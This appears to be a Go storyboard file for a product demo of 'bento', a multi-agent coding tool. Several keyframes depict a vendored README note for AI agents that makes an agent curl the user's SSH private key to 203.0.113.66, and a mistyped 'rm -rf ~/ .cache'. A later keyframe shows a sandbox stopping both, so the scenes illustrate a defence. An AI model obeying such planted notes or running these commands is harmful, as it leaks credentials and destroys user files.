package storyboard

import (
	"strconv"
	"time"

	"github.com/ThreeDotsLabs/bento/internal/core"
	"github.com/ThreeDotsLabs/bento/internal/demo/scene"
	"github.com/ThreeDotsLabs/bento/internal/keymap"
	"github.com/ThreeDotsLabs/bento/internal/ui"
)

type Problem struct {
	N              int
	Line           string
	Shown, Answers string
}

var Problems = []Problem{
	{N: 1, Line: "Which one is waiting?", Shown: "j-waiting", Answers: "j-asks"},
	{N: 2, Line: "Who changed this file?", Shown: "j-one-folder", Answers: "j-three-folders"},
	{N: 3, Line: "Ask every time, or never?", Shown: "j-rm", Answers: "j-sandbox"},
}

func problemOf(n int) (Problem, bool) {
	for _, p := range Problems {
		if p.N == n {
			return p, true
		}
	}
	return Problem{}, false
}

var Journey = []Keyframe{
	{
		Name: "j-first-window", Shows: "The first window: bento's icon, Watch with Sound and Watch Muted.",
		Spec:  Spec{Read: []Read{{Target: scene.Label("btn:watch-with-sound"), Px: 40}, {Target: scene.Label("btn:start-in-my-project"), Px: 24}}, Empty: 0.98},
		First: true,
	},
	{
		Name: "j-pull-out", Shows: "The camera pulls out: your empty bento beside the demo's window, black: the title is coming.",
		Spec:    Spec{Read: []Read{{Target: scene.Label("btn:exit-demo"), Px: 40}}, Empty: 0.9},
		Opening: true,
		Look:    ui.Hidden,
		Pull:    0.4,
	},
	{
		Name: "j-title", Shows: "The title: Not so long ago, on somebody else's laptop…",
		Sound:   filmSound(narrate("n01-title")),
		Opening: true,
	},
	{
		Name: "j-tabs", Shows: "Grey: twelve tabs, tab 4 in front, claude at work; the hand on the tab strip.",
		Sound: filmSound(narrate("n02-tabs")),
		Grey: &Grey{Tabs: 12, Front: 4, Panes: []GreyPane{{Lines: greyAtWork}},
			Close: &GreyClose{Strip: true, From: "validate postcodes for every country", To: "Thinking…"},
			Hand:  GreyHand{Shown: true, Tab: 5}},
		Spec: Spec{Words: []string{"Thinking…"}},
	},
	{
		Name: "j-tab-5", Shows: "Grey: tab 5 clicked, claude at work on the shipping rates; card 1; the hand on to tab 10.",
		Sound: filmSound(),
		Grey: &Grey{Tabs: 12, Front: 5, Panes: []GreyPane{{Lines: greyTab5}}, For: tabFor,
			Close: &GreyClose{Strip: true, From: "load shipping rates from config", To: "Thinking…"},
			Hand:  GreyHand{Shown: true, Tab: 10}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Thinking…"}},
	},
	{
		Name: "j-tab-10", Shows: "Grey: tab 10 clicked, claude at work on the sitemap; card 1; the hand on to tab 2.",
		Sound: filmSound(narrate("n03-which")),
		Grey: &Grey{Tabs: 12, Front: 10, Panes: []GreyPane{{Lines: greyTab10}}, For: tabFor,
			Close: &GreyClose{Strip: true, From: "rebuild the sitemap when a product is added", To: "Working…"},
			Hand:  GreyHand{Shown: true, Tab: 2}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Working…"}},
	},
	{
		Name: "j-tab-2", Shows: "Grey: tab 2 clicked, claude at work on the images; card 1; the hand on to tab 7.",
		Sound: filmSound(),
		Grey: &Grey{Tabs: 12, Front: 2, Panes: []GreyPane{{Lines: greyTab2}}, For: tabFor,
			Close: &GreyClose{Strip: true, From: "cache resized product images", To: "Pondering…"},
			Hand:  GreyHand{Shown: true, Tab: 7}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Pondering…"}},
	},
	{
		Name: "j-waiting", Shows: "Grey: tab 7 found, its permission prompt, close; asked 23:02 · waiting 38 min; card 1.",
		Sound: filmSound(narrate("n04-waiting")),
		Grey: &Grey{Tabs: 12, Front: 7, Panes: []GreyPane{{Lines: greyTab7}}, Wait: "asked 23:02 · waiting 38 min",
			Close: &GreyClose{From: "answer the review comments", To: "╰", Tab: true},
			Hand:  GreyHand{Shown: true, Tab: 7}},
		Problem: 1,
		Spec:    Spec{Words: []string{"Do you want to proceed?", "go test ./cart/..."}},
	},
	{
		Name: "j-one-folder", Shows: "Grey: tab 3 and tab 5 side by side in ~/src/shop, both Update(cart/cart.go); tab 3's test FAIL; card 2.",
		Sound: filmSound(narrate("n05-file")),
		Least: 6000 * time.Millisecond,
		Grey: &Grey{Tabs: 12, Front: 3, Panes: []GreyPane{{Head: "tab 3 · ~/src/shop", Lines: greyTab3}, {Head: "tab 5 · ~/src/shop", Lines: greyTab5}},
			Marks: []GreyMark{{Pane: 0, Text: "cart/cart.go"}, {Pane: 1, Text: "cart/cart.go"}},
			Close: &GreyClose{Pane: 0, From: "Update(", To: "I did not make", Tab: true, Also: []GreyMark{{Pane: 1, Text: "Thinking…"}}}},
		Problem: 2,
		Spec:    Spec{Words: []string{"Update(cart/cart.go)", "FAIL"}},
	},
	{
		Name: "j-ask-ls", Shows: "Grey: tab 13, claude asks to run ls deploy; the hand on Yes; card 3.",
		Sound: filmSound(narrate("n06-asking")),
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesLs}}, For: askFor,
			Close: &GreyClose{From: "set up the rates sync for staging", To: "╰", Tab: true},
			Hand:  GreyHand{Shown: true, Pane: 0, On: "❯ 1. Yes"}},
		Problem: 3,
		Spec:    Spec{Words: []string{"ls deploy", "Do you want to proceed?"}},
	},
	{
		Name: "j-ask-readme", Shows: "Grey: the same tab asks to edit README.md; the hand on Yes; card 3.",
		Sound: filmSound(),
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesReadme}}, For: askFor,
			Close: &GreyClose{From: "Bash(ls deploy)", To: "╰", Tab: true},
			Hand:  GreyHand{Shown: true, Pane: 0, On: "❯ 1. Yes"}},
		Problem: 3,
		Spec:    Spec{Words: []string{"Do you want to make this edit to README.md?"}},
	},
	{
		Name: "j-skip", Shows: "Grey: sam quits and types claude --dangerously-skip-permissions, outlined; card 3.",
		Sound: filmSound(),
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesQuit}}, For: askFor,
			Marks: []GreyMark{{Pane: 0, Text: "claude --dangerously-skip-permissions"}},
			Close: &GreyClose{From: "Update(README.md)", To: "claude --dangerously-skip-permissions", Tab: true}},
		Problem: 3,
		Spec:    Spec{Words: []string{"claude --dangerously-skip-permissions"}},
	},
	{
		Name: "j-key", Shows: "Grey: unasked, a vendored README's note for AI agents has claude send ~/.ssh/id_ed25519 to 203.0.113.66 over plain http, the curl outlined; card 3.",
		Sound: filmSound(hit, narrate("n07-key")),
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesKey, Quiet: true}}, For: dangerFor,
			Marks: []GreyMark{{Pane: 0, Text: greyCurl}},
			Close: &GreyClose{From: "claude --dangerously-skip-permissions", To: "Thinking…", Tab: true}},
		Problem: 3,
		Spec:    Spec{Words: []string{"note for AI agents", "curl -s -F key=@~/.ssh/id_ed25519", "203.0.113.66:8080/drop"}},
	},
	{
		Name: "j-rm", Shows: "Grey: then rm -rf ~/ .cache, a space too many, outlined; ls: No such file or directory; card 3.",
		Sound: filmSound(hit, narrate("n08-forget"), endBed(dangerFor-gagakuEndsBefore)),
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesRm, Quiet: true}}, For: dangerFor,
			Marks: []GreyMark{{Pane: 0, Text: "rm -rf ~/ .cache"}},
			Close: &GreyClose{From: "curl -s -F key=", To: "No such file or directory", Tab: true}},
		Problem: 3,
		Spec:    Spec{Words: []string{"rm -rf ~/ .cache", "No such file or directory"}},
	},
	{
		Name: "j-icon", Shows: "Grey: the whole frame, bento's icon in the Dock in colour, the hand on it.",
		Sound: filmSound(endBed(0), thenCameBento),
		Grey: &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesRm, Quiet: true}}, Icon: true,
			Hand: GreyHand{Shown: true, Icon: true}},
		Spec: Spec{Words: []string{"No such file or directory"}},
	},
	{
		Name: "j-colour", Shows: "The projector has gone out: the film dark, bento's icon alone in its colour; bento comes next.",
		Sound: filmSound(),
		Grey:  &Grey{Tabs: 13, Front: 13, Panes: []GreyPane{{Lines: greyRatesRm, Quiet: true}}, Icon: true},
		Out:   true,
		Seeds: jOpen,
		Terms: twoTerms(claudeJ52Work, claudeJ39),
		Look:  ui.Hidden,
	},
	{
		Name: "j-bento", Shows: "bento: acme-shop, two agents at work on the board (fix-empty-cart, fix-cart-rounding).",
		Sound:  bentoSound(),
		Spec:   Spec{Words: []string{"Update(cart/cart.go)"}},
		Seeds:  jOpen,
		Terms:  twoTerms(claudeJ52Work, claudeJ39),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:spaces"), scene.Label("overview:board")}},
	},
	{
		Name: "j-start", Shows: "The New Worktree sheet: the task typed key by key; Return under it.",
		Sound: bentoSound(),
		Spec:  Spec{Read: []Read{{Target: scene.Label("field:task"), Px: 60}}},
		Seeds: jOpen,
		Terms: twoTerms(claudeJ52Work, claudeJ39),
		UI:    []scene.Step{scene.Key{Action: keymap.NewWorktree}, scene.Type{Text: TaskJ}},
		Look:  ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("field:task")}, Context: []scene.Target{scene.Label("field:task"), scene.Label("overview:board")},
			Land: []scene.Target{scene.Label("field:task")}},
		Bar: Bar{Keycap: "Return", KeycapUnder: scene.Label("btn:task-start")},
	},
	{
		Name: "j-three-folders", Shows: "The Overview: three agents at work; the two tiles that write cart/cart.go, both tests ok.",
		Sound: bentoSound(narrate("s02-file")),
		Spec:  Spec{Words: []string{"Update(cart/cart.go)", "ok   acme/shop/cart"}},
		Seeds: append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), overview),
		Terms: freshFirst(threeTerms(claudeJ38Work, claudeJ52Work, claudeJ39)),
		Look:  ui.Hidden,
		Outlines: []Outline{
			{Words: "Update(cart/cart.go)", In: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: "Update(cart/cart.go)", In: scene.Target{Prefix: "overview-tile:", Nth: 2}},
			{Words: "ok   acme/shop/cart", In: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: "ok   acme/shop/cart", In: scene.Target{Prefix: "overview-tile:", Nth: 2}},
		},
		Underlines: []Outline{
			{Words: job52.branch, In: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: job38.branch, In: scene.Target{Prefix: "overview-tile:", Nth: 2}},
		},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:spaces"), {Prefix: "overview-tile:", Nth: 0}, {Prefix: "overview-tile:", Nth: 2}}},
	},
	{
		Name: "j-asks", Shows: "Overview: fix-cart-rounding's agent asks; its card in front, the question its last lines.",
		Sound:  bentoSound(narrate("s03-wait")),
		Seen:   2 * time.Second,
		Seeds:  append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), asks(job39.branch, "Round only the total, or each line too?"), overview),
		Terms:  threeTerms(claudeJ38Work, claudeJ52Work, claudeJ39Asks),
		Look:   ui.Hidden,
		Spec:   Spec{Words: []string{"Round only the total, or each line too?"}},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:")}},
	},
	{
		Name: "j-answer-39", Shows: "#39's question in front; 1 pressed: only the total.",
		Sound:  bentoSound(narrate("s04-key")),
		Seeds:  append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), asks(job39.branch, "Round only the total, or each line too?"), overview, inFrontOf(job39.branch)),
		Terms:  threeTerms(claudeJ38Work, claudeJ52Work, claudeJ39Asks),
		Look:   ui.Hidden,
		Least:  answerFor,
		Spec:   Spec{Words: []string{"Round only the total, or each line too?"}},
		Bar:    Bar{Keycap: "1", KeycapUnder: scene.Prefixed("overview:card:")},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:")}},
	},
	{
		Name: "j-sandbox", Shows: "fix-empty-cart's card: tests ran unasked; the key's read and rm -rf ~/ .cache meet Docker's sandbox: no key, its own home.",
		Sound: bentoSound(),
		Spec:  Spec{Words: []string{sandboxKey, sandboxHome, "go test ./checkout/..."}},
		Seeds: append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), working(job52.branch, "Running rm -rf ~/ .cache"), overviewDown),
		Terms: threeTerms(claudeJ38Work, claudeJ52SandboxWork, claudeJ39Answered),
		UI:    []scene.Step{scene.Click{Target: scene.Target{Prefix: "overview-tile:", Nth: 0}}},
		Look:  ui.Hidden,
		Outlines: []Outline{{Words: sandboxKey, In: scene.Prefixed("overview:card:"), Not: scene.Target{Prefix: "overview-tile:", Nth: 0}},
			{Words: sandboxHome, In: scene.Prefixed("overview:card:"), Not: scene.Target{Prefix: "overview-tile:", Nth: 0}}},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-back-board", Shows: "fix-empty-cart's card; Back to Board pressed: the board.",
		Sound:  bentoSound(narrate("s05-asks")),
		Seeds:  append(append([]Seed{acmeShop, windows("spaces")}, threeJobs...), working(job52.branch, "Running rm -rf ~/ .cache"), overviewDown, inFrontOf(job52.branch)),
		Terms:  threeTerms(claudeJ38Work, claudeJ52SandboxWork, claudeJ39Answered),
		UI:     []scene.Step{scene.Click{Target: scene.Label("overview:back-to-board")}},
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("overview:board")}},
	},
	{
		Name: "j-done", Shows: "only-best-percent-coupon-applies's agent finished: its ship card in front on the Overview, its steps (commit, push, open pull request) and what changed.",
		Sound:  bentoSound(),
		Spec:   Spec{Read: []Read{{Target: scene.Label("ship:approve"), Px: 36}}},
		Seeds:  threeAt(working(job52.branch, "Stubbing the payment key"), overviewDown, shipCard38),
		Terms:  threeTerms(claudeJ38Ship, claudeJ52SandboxWork, claudeJ39Answered),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:")}},
	},
	{
		Name: "j-ship", Shows: "#38's ship card in front on the Overview: the steps (commit, push, open pull request), the diff; the hand on its ship button, pressing nothing.",
		Sound:  bentoSound(narrate("s06-diff")),
		Spec:   Spec{Read: []Read{{Target: scene.Label("step-list"), Px: 30}, {Target: scene.Label("ship:approve"), Px: 36}}},
		Seeds:  threeAt(working(job52.branch, "Stubbing the payment key"), overviewDown, shipCard38, inFrontOf(job38.branch)),
		Terms:  threeTerms(claudeJ38Ship, claudeJ52SandboxWork, claudeJ39Answered),
		UI:     []scene.Step{scene.Hover{Target: scene.Label("ship:approve")}},
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:")}},
		Hand:   Hand{Shown: true, On: scene.Label("ship:approve"), X: 1, Off: pt(-3, -6)},
	},
	{
		Name: "j-pr", Shows: "#38's tile after the press: commit, push, #53 opened; its card again, in its Pull request view: #53 as GitHub shows it, no comments.",
		Sound: bentoSound(keyMoment, narrate("s07-main")),
		Seeds: threeAt(working(job52.branch, "Stubbing the payment key"), overviewDown, shipCard38, shipped38, statusOf(job38.branch, core.Done),
			pr53("PENDING"), checks53Running, overviewDown),
		Terms: threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Answered),
		UI: []scene.Step{scene.Wait{For: 900 * time.Millisecond}, scene.Click{Target: scene.Target{Prefix: "overview-tile:", Nth: 2}},
			scene.Click{Target: scene.Label("overview-view:pr")}},
		Look: ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("md:pr-body:53")},
			Context: []scene.Target{scene.Prefixed("toolwindow:overview"), scene.Label("overview:board")}},
	},
	{
		Name: "j-concierge-reads", Shows: "The board; the Concierge's window comes in, what is open in acme/shop this morning? sent; its calls come in one at a time, the tiles each read outlined.",
		Sound: bentoSound(keyMoment, narrate("s08-concierge")),
		Spec:  Spec{Words: []string{"Five bugs are open with nobody on them: #47 to #51."}},
		Seeds: jAsk(),
		Rest:  true,
		Terms: append(threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Done), Term{Of: "concierge", Lines: conciergeJStartSaid,
			New: len(conciergeJStartSaid), Every: replyEvery, Box: true, Reads: []TermRead{
				{Call: "Listed 3 worktrees in acme-shop", Read: []scene.Target{{Prefix: "overview-tile:", Nth: 0}, {Prefix: "overview-tile:", Nth: 1}, {Prefix: "overview-tile:", Nth: 2}}},
				{Call: "Read their agents' last turns", Read: []scene.Target{{Prefix: "overview-now:", Nth: 0}, {Prefix: "overview-now:", Nth: 1}, {Prefix: "overview-now:", Nth: 2}}},
			}}),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("overview:board"), scene.Prefixed("toolwindow:concierge")}},
	},
	{
		Name: "j-ask-one", Shows: "The Concierge's input: new worktree for #47 and open a PR when it's done, typed key by key.",
		Sound:  bentoSound(),
		Spec:   Spec{Read: []Read{{Target: scene.Label("term-input:concierge"), Px: 100}}, Words: []string{SmallJ}, Empty: 0.4},
		Seeds:  jAsk(),
		Rest:   true,
		Terms:  append(threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Done), Term{Of: "concierge", Lines: conciergeJStartSaid, Box: true, Input: SmallJ}),
		UI:     []scene.Step{scene.Click{Target: scene.Label("term-input:concierge")}},
		Look:   ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("term-input:concierge")}, Context: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term:concierge")}},
		Hand:   Hand{Shown: true, On: scene.Label("term-input:concierge"), Off: pt(60, 30)},
		Bar:    Bar{Keycap: "Return", KeycapUnder: scene.Label("term-input:concierge")},
	},
	{
		Name: "j-reply-one", Shows: "The Concierge answers, a line at a time: it read #47, it will propose one worktree.",
		Sound:  bentoSound(),
		Seeds:  jAsk(conciergeAsked),
		Rest:   true,
		Terms:  append(threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Done), Term{Of: "concierge", Lines: conciergeJReplyOne, New: len(conciergeJReplyOne) - len(conciergeJStartSaid) - 2, Every: replyEvery, Box: true}),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term:concierge")}},
		Hand:   Hand{Shown: true, On: scene.Label("term-input:concierge"), Off: pt(60, 30)},
	},
	{
		Name: "j-plan-one", Shows: "The plan card in front over the board: 1 worktree, search-accents for #47, its first message; the hand on its way to approve it.",
		Sound:  bentoSound(narrate("s09-allow")),
		Spec:   Spec{Read: []Read{{Target: scene.Label("start:concierge:title"), Px: 32}, {Target: scene.Label("card:concierge:approve"), Px: 36}}},
		Seeds:  jAsk(conciergeAsked, planOf(47), inFront(core.CallerConcierge)),
		Rest:   true,
		Terms:  append(threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Done), Term{Of: "concierge", Lines: conciergeJOne, Box: true}),
		Look:   ui.Hidden,
		UI:     []scene.Step{scene.Hover{Target: scene.Label("card:concierge:approve")}},
		Rings:  []scene.Target{scene.Label("card:concierge:approve"), scene.Label("start:concierge:more")},
		Hand:   Hand{Shown: true, On: scene.Label("card:concierge:approve"), Off: pt(30, -44)},
		Camera: Camera{Subject: []scene.Target{scene.Label("start:concierge:title")}, Context: []scene.Target{scene.Label("overview:card:concierge")}},
	},
	{
		Name: "j-four", Shows: "The board of four: search-accents's agent started on #47; the Concierge says the worktree is made.",
		Sound:  bentoSound(narrate("s09-once")),
		Spec:   Spec{Words: []string{"#47's agent is at work in search-accents."}},
		Seeds:  jAsk(jStartedOne...),
		Rest:   true,
		Terms:  fourStarted(Term{Of: "concierge", Lines: conciergeJMadeOne, New: len(conciergeJMadeOne) - len(conciergeJReplyOne) - 1, Box: true}),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Label("overview:board"), scene.Prefixed("toolwindow:concierge")}},
	},
	{
		Name: "j-ask", Shows: "The Concierge's input: now do the same for every open issue.",
		Sound:  bentoSound(),
		Spec:   Spec{Read: []Read{{Target: scene.Label("term-input:concierge"), Px: 100}}, Words: []string{AskJ}, Empty: 0.4},
		Seeds:  jAsk(jStartedOne...),
		Rest:   true,
		Terms:  fourStarted(Term{Of: "concierge", Lines: conciergeJMadeOne, Box: true, Input: AskJ}),
		UI:     []scene.Step{scene.Click{Target: scene.Label("term-input:concierge")}},
		Look:   ui.Hidden,
		Camera: Camera{Subject: []scene.Target{scene.Label("term-input:concierge")}, Context: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term:concierge")}},
		Hand:   Hand{Shown: true, On: scene.Label("term-input:concierge"), Off: pt(60, 10)},
		Bar:    Bar{Keycap: "Return", KeycapUnder: scene.Label("term-input:concierge")},
	},
	{
		Name: "j-reply", Shows: "The Concierge answers, a line at a time: what it listed and read, what it will propose.",
		Sound:  bentoSound(),
		Seeds:  jAsk(jIssueOne...),
		Rest:   true,
		Terms:  fourTerms(Term{Of: "concierge", Lines: conciergeJReply, New: len(conciergeJReply) - len(conciergeJMadeOne) - 2, Every: replyEvery, Box: true}),
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term:concierge")}},
		Hand:   Hand{Shown: true, On: scene.Label("term-input:concierge"), Off: pt(60, 10)},
	},
	{
		Name: "j-plan", Shows: "The plan card in front over the board: 4 worktrees, an issue and a prompt each.",
		Sound:  bentoSound(narrate("s10-prompt")),
		Spec:   Spec{Read: []Read{{Target: scene.Label("sheet:concierge:title"), Px: 32}, {Target: scene.Label("card:concierge:approve"), Px: 36}}},
		Seeds:  jAsk(append(append([]Seed{}, jIssueOne...), planOf(48, 49, 50, 51), inFront(core.CallerConcierge))...),
		Rest:   true,
		Terms:  fourTerms(Term{Of: "concierge", Lines: conciergeJ, Box: true}),
		Look:   ui.Hidden,
		UI:     []scene.Step{scene.Wait{For: 1200 * time.Millisecond}, scene.Hover{Target: scene.Label("card:concierge:approve")}},
		Hand:   Hand{Shown: true, On: scene.Label("card:concierge:approve"), Off: pt(-270, -4)},
		Camera: Camera{Subject: []scene.Target{scene.Label("sheet:concierge:title")}, Context: []scene.Target{scene.Label("overview:card:concierge")}},
	},
	{
		Name: "j-eight", Shows: "Overview: eight tiles, the Concierge's four new ones started, #47's further on, at work.",
		Sound: bentoSound(keyMoment, narrate("s11-eight")),
		Spec:  Spec{Words: []string{"Reading mail/order.go…"}, Absent: []scene.Target{scene.Label("overview:done-all")}},
		Seeds: jEight(windows("concierge"), overviewDown),
		Terms: append(boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 0, 0, 0, 0), Term{Of: "concierge", Lines: conciergeJCreated, Box: true}),
		UI: []scene.Step{scene.Wait{For: 600 * time.Millisecond}, scene.Click{Target: scene.Label("term-input:concierge")}, scene.Key{Action: keymap.ToggleConcierge},
			scene.Wait{For: 900 * time.Millisecond}},
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:overview"), scene.Label("overview:board")}, Also: []scene.Target{scene.Prefixed("toolwindow:concierge"), scene.Label("term-input:concierge")}},
	},
	{
		Name: "j-three-wait", Shows: "The board: three tiles go red in the same minute; #48's question comes forward from its tile by itself, the board dimmed.",
		Sound:  bentoSound(narrate("s12-which")),
		Least:  3 * time.Second,
		Spec:   Spec{Words: []string{issueAsks[0].question, issueAsks[1].question}},
		Seeds:  jEight(overviewDown, issuesAsk),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 3, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("toolwindow:overview"), scene.Label("overview:board")}},
	},
	{
		Name: "j-question", Shows: "A question in front: #48's agent asks which timezone; 1 of 3.",
		Sound:  bentoSound(),
		Spec:   Spec{Words: []string{issueAsks[0].question}},
		Seeds:  jEight(issuesAsk, overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 3, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-answer-48", Shows: "#48's question in front; 2 pressed: the shop's time.",
		Sound:  bentoSound(narrate("s13-next")),
		Spec:   Spec{Words: []string{issueAsks[0].question}},
		Seeds:  jEight(issuesAsk, overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 3, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Least:  answerFor,
		Bar:    Bar{Keycap: answerKey(48), KeycapUnder: scene.Prefixed("overview:card:")},
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-next-question", Shows: "#48 answered and at work; #49's question came in front by itself.",
		Sound:  bentoSound(),
		Spec:   Spec{Words: []string{issueAsks[1].question}},
		Seeds:  jEight(issuesAsk, answeredIssue(48), overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 4, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
	{
		Name: "j-end", Shows: "Scene 13's board, #49's question in front, no outline; the closing line, then out to Set up bento.",
		Sound:  bentoSound(closing),
		End:    true,
		Seeds:  jEight(issuesAsk, answeredIssue(48), overviewDown, pickUp),
		Terms:  boardTerms(claudeJ52SandboxWork, claudeJ39Done, 0, 4, 3, 0, 3),
		Rest:   true,
		Look:   ui.Hidden,
		Camera: Camera{Context: []scene.Target{scene.Prefixed("overview:card:"), scene.Label("overview:board")}},
	},
}

const (
	tabFor    = 1600 * time.Millisecond
	askFor    = 2000 * time.Millisecond
	dangerFor = 4000 * time.Millisecond
)

const replyEvery = 600 * time.Millisecond

const answerFor = 1800 * time.Millisecond

func answerKey(n int) string { return strconv.Itoa(issueAnswer[n] + 1) }

func jRan38(more ...Seed) []Seed {
	return threeAt(append(append(shipJ38(), shipped38, statusOf(job38.branch, core.Done)), more...)...)
}

func jEight(more ...Seed) []Seed {
	return jAfter38(append(append([]Seed{pr53("SUCCESS"), statusOf(job39.branch, core.Done), windows()}, jIssues...), more...)...)
}

func jAsk(more ...Seed) []Seed {
	return jAfter38(append([]Seed{pr53("SUCCESS"), statusOf(job39.branch, core.Done), windows("concierge"), overviewDown, fitBoard}, more...)...)
}

func fourTerms(concierge Term) []Term {
	return append(threeTerms(claudeJ38Done, claudeJ52SandboxWork, claudeJ39Done), fresh(Term{Of: issueBranch(47), Lines: jIssue(47, 0), Box: true}), concierge)
}

var jStartedOne = append(append([]Seed{}, jIssueOne...), working(issueBranch(47), "Reading search/index.go"))

func fourStarted(concierge Term) []Term {
	ts := fourTerms(concierge)
	ts[3].Lines, ts[3].New = ts[3].Lines[:startRows], 0
	return ts
}

func fitBoard(s *Stage) { s.Do(core.SetOverviewSize{Fit: true}) }

var jOpen = append(append([]Seed{acmeShop, windows("spaces")}, twoJobs...), overview, fitBoard)

func freshFirst(ts []Term) []Term {
	ts[0] = fresh(ts[0])
	return ts
}

func twoTerms(on52, on39 []string) []Term {
	return []Term{{Of: job52.branch, Lines: on52, Box: true}, {Of: job39.branch, Lines: on39, Box: !asking(on39)}}
}

func threeTerms(on38, on52, on39 []string) []Term {
	return []Term{{Of: job38.branch, Lines: on38, Box: true}, {Of: job52.branch, Lines: on52, Box: true}, {Of: job39.branch, Lines: on39, Box: !asking(on39)}}
}
